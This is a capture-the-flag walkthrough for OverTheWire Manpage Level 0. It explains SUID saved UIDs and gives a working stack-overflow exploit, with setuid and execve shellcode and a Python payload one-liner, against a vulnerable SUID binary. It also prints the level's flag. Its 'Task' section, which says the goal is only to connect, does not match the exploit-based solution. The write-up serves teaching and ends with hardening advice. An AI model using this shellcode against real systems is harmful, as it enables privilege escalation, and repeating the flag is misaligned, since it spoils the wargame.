---
title: "OverTheWire Manpage — Level 0"
description: "A step by step tutorial for OverTheWire Manpage Level 0."
pubDate: "2025-05-10"
slug: "overTheWire-Manpage-Level-0"
category: "Pwn"
series: "manpage"
seriesOrder: 0
difficulty: "Advanced"
tags: ["overthewire", "pwn", "linux", "ssh", "gdb", "xor", "suid"]
officialUrl: "https://overthewire.org/wargames/manpage/manpage0.html"
comments: true
readingTime: 7
---

## Login

Use the following SSH command to connect to the Manpage server.

```bash
ssh manpage0@manpage.labs.overthewire.org -p 2224
# password: manpage0
```

## Task

Log into the **Manpage** server via SSH and confirm you are inside the `manpage0` environment. After login, list `/manpage/` to see the game materials you will use in later levels.

The goal for this first level is simply to **connect successfully** and get comfortable with the `man` (manual pages) tool you will rely on later.

## A little bit of Theory

* **SSH (Secure Shell)** provides encrypted remote access.
* Basic syntax:

  ```bash
  ssh <username>@<server> -p <port>
  ```

  Here, the username is `manpage0`, the host is `manpage.labs.overthewire.org`, and the non‑default port is `2224`.
* On first connection, SSH will ask you to trust the host key; answering `yes` stores it in `~/.ssh/known_hosts`.
* After successful login you land in the user’s **home directory** (`~`).
* **Man pages** are built‑in docs for Unix/Linux tools and APIs:

  * `man <command>` opens a manual.
  * `man <section> <name>` targets a specific section (e.g., `man 5 crontab`).
  * Search inside a man page with `/keyword`, then `n`/`N`.
  * `man -k <keyword>` / `apropos <keyword>` searches by description.
  * Handy references: `man 7 man-pages`, `man 7 regex`.

### SUID, Saved UIDs, and `setuid(getuid())`

Listing `/manpage/` reveals `/manpage/manpage0`, a 32-bit binary owned by `manpage1` with the **set-user-ID (`SUID`)** permission bit set. Normally, a process runs with the user ID of whoever launched it. When the Linux kernel executes an SUID binary via `execve()`, it sets three distinct user IDs on the process:

* **Real UID (`ruid`):** The user who started the program (`manpage0`, UID `17000`).
* **Effective UID (`euid`):** The file owner (`manpage1`, UID `17001`), used for permission checks such as reading `/etc/manpage_pass/manpage1`.
* **Saved set-user-ID (`suid`):** A backup copy of the privileged `euid` (`17001`) retained by the kernel.

Look closely at `setuid(getuid());` in the C source. When a **non-root** process (`euid != 0`) calls `setuid(ruid)`, POSIX/Linux only updates the **effective** UID to `17000`—it leaves the **saved** UID untouched at `17001`! Because `suid` is still `17001`, a later `setuid(17001)` call from our shellcode is permitted by the kernel and restores `euid = 17001` before spawning `/bin/sh`. (If the author had instead called `setresuid(ruid, ruid, ruid)`, the saved UID would also be wiped and re-escalation would fail with `EPERM`.)

### x86-32 Stack Frames & `int 0x80` Syscalls

On 32-bit x86 (`cdecl`), `main` allocates `buf[256]` on the stack, which grows downward toward lower memory addresses, while `strcpy(buf, argv[1])` writes upward toward higher addresses until it hits a `\x00` null byte:

```text
Low addresses                                           High addresses
+---------------------+------------+-----------+----------------------+
|     buf[256]        | saved EBP  | saved EIP |   argc / argv ...    |
|  [NOPs + shellcode] |  (4 bytes) | (4 bytes) |                      |
+---------------------+------------+-----------+----------------------+
^-- 0xffffd4d8 (approx)            ^-- offset 260 overwritten
```

Because `strcpy` performs no bounds checking, writing past the 256-byte buffer and the 4-byte saved `EBP` (or compiler alignment padding, totaling **260 bytes** here) overwrites the **saved return address (`EIP`)**. When `main` hits `return 0`, the `ret` instruction pops that overwritten 4-byte little-endian address into `EIP` and jumps into our NOP sled.

Notice one subtlety in the assembly stub: instead of `mov eax, 23` or `mov ebx, 17001`, the stub zeroes `eax` and `ebx` with `xor` and loads only `al` (`0x17` = 23, `sys_setuid` on i386) and `bx` (`0x4269` = 17001). Writing full 32-bit immediate values would embed `\x00` bytes into the machine code, causing `strcpy()` to stop copying halfway through the payload. Once `int 0x80` restores `euid = 17001`, the second stub invokes `sys_execve` (`al = 0x0b`) with `"/bin//sh"` to hand us a `manpage1` shell.

## Solution

**Vulnerable program (given):**

```c
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
#include <string.h>

int main(int argc, char *argv[]){
    char buf[256];
    setuid( getuid() );
    strcpy(buf, argv[1]);
    return 0;
}
```

We can easily get code execution by placing shellcode into `buf` (copied by `strcpy`) and returning to it. However, `setuid(getuid())` drops the program’s elevated privileges (effective UID), so we first need to **restore** the target UID before spawning a shell.

**Privilege-restore stub (i386):**

```asm
section .text
    global _start

_start:
    xor ebx, ebx
    xor eax, eax
    mov al, 0x17        ; sys_setuid
    mov bx, 0x4269      ; 0x4269 == 17001 (uid of manpage1)
    int 0x80
```

The code above triggers syscall **23** (`setuid`) with argument **17001**, which corresponds to the `manpage1` user ID.

**Build and extract shellcode:**

```bash
nasm -f elf setuid.asm
ld -m elf_i386 -s -o setuid setuid.o
objdump -M intel -d setuid
# shellcode: \x31\xdb\x31\xc0\xb0\x17\x66\xbb\x69\x42\xcd\x80
```

From analysis we need **260 bytes** of padding to reach/control EIP. The final payload layout is:

* NOP sled (100 bytes)
* `setuid(17001)` shellcode
* `/bin/sh` shellcode
* Padding (120 × `A`)
* Return address → into the sled

**Exploit invocation:**

```bash
/manpage/manpage0 $(python3 -c 'import sys,struct;
payload  = b"\x90"*100
payload += b"\x31\xdb\x31\xc0\xb0\x17\x66\xbb\x69\x42\xcd\x80"
payload += b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"
payload += b"\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80\x31\xc0\x40\xcd\x80"
payload += b"A"*120
payload += struct.pack("<I", 0xffffd4d8)  # example return address, adjust via gdb
sys.stdout.buffer.write(payload)')
```

This yielded a shell and the flag `deesohwuno`.

### Why this works

* `setuid(getuid())` removes prior privilege; our injected stub **re-acquires** the intended UID (`17001`) via syscall `setuid(17001)`.
* Control over EIP at offset **260** lets us redirect execution into the NOP sled placed in `buf`.
* After privileges are restored, the classic `/bin/sh` shellcode successfully spawns a shell with the required permissions.
* The chosen return address points back into the sled, increasing reliability.

### Companion inspection: verifying the binary statically

Before firing up `gdb`, it helps to inspect the ELF headers and disassembly with `readelf` and `objdump`:

```bash
readelf -l /manpage/manpage0 | grep -A1 GNU_STACK
objdump -M intel -d /manpage/manpage0
```

* In `readelf -l`, checking the `GNU_STACK` program header confirms whether the stack has the **`RWE`** (Read-Write-Execute) flags enabled—without `E`, jumping into shellcode inside `buf` would immediately fault.
* In `objdump`, reading `main`'s prologue (`sub esp, ...`) and the `lea` passed to `strcpy` confirms the exact distance from `&buf` to saved `EIP` (`260` bytes) without trial-and-error crashes.
* **Debugging note on SUID + `gdb`/`strace`:** Whenever you run an SUID binary under `gdb`, `ltrace`, or `strace` as an unprivileged user, the Linux kernel ignores the SUID bit (`ptrace` safety rule). That means `setuid(17001)` will fail with `EPERM` inside `gdb` even when your exploit is completely valid. Use `gdb` only to find `&buf` and verify `EIP` control, then run the payload directly in your shell. Also remember that `gdb` adds extra environment variables (`LINES`, `COLUMNS`) and alters `argv[0]`, shifting stack addresses by a few dozen bytes compared to direct execution—that is why a 100-byte `\x90` NOP sled makes the return address forgiving.

## Hardening note: why modern compilers stop this

Four layers of defense-in-depth eliminate this entire bug class on contemporary Linux systems:

1. **Fixing the C code:** Replace `strcpy(buf, argv[1])` with bounded copying (`snprintf(buf, sizeof(buf), "%s", argv[1])` or explicit `strlen` validation before copying), and drop privileges irreversibly with `setresuid(ruid, ruid, ruid)` so the saved UID cannot be reclaimed.
2. **Non-Executable Stack (NX / `W^X`):** Modern toolchains mark `GNU_STACK` as `RW` (no `E`). Even if an attacker controls `EIP`, the CPU refuses to fetch instructions from stack memory.
3. **Stack Canaries (`-fstack-protector-strong`):** The compiler places a random secret value between `buf` and saved `EIP` and verifies it before `ret`, aborting on any linear overflow.
4. **ASLR + PIE (`-fPIE -pie`):** Randomizing the stack base on every execution defeats hardcoded return addresses like `0xffffd4d8`.

## Troubleshooting quick tips

* `ssh: connect to host ... port 2224: Connection timed out` → Check connectivity/firewall; ensure `-p 2224` is present.
* `Permission denied` → Re‑check username/password (`manpage0`/`manpage0`).
* `Host key verification failed` → Remove the stale key from `~/.ssh/known_hosts` and retry.
* `Segmentation fault` or `Illegal instruction` when running the exploit outside `gdb` → Your `0xffffd4d8` address missed the NOP sled due to environment size differences; inspect `env` length or shift the return address in ±32-byte steps around `&buf + 48`.
* Shell spawns, but `id` still shows `manpage0` → Double-check that your `setuid` shellcode ran *before* `/bin/sh` and that `0x4269` matches `id -u manpage1`.

---

**Congrats 🎉** You’ve successfully completed **Level 0** and are ready for **Level 0 → 1**, where you’ll start using `man` intentionally to hunt for answers.

---

## Thanks for reading!

See you in the next level — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
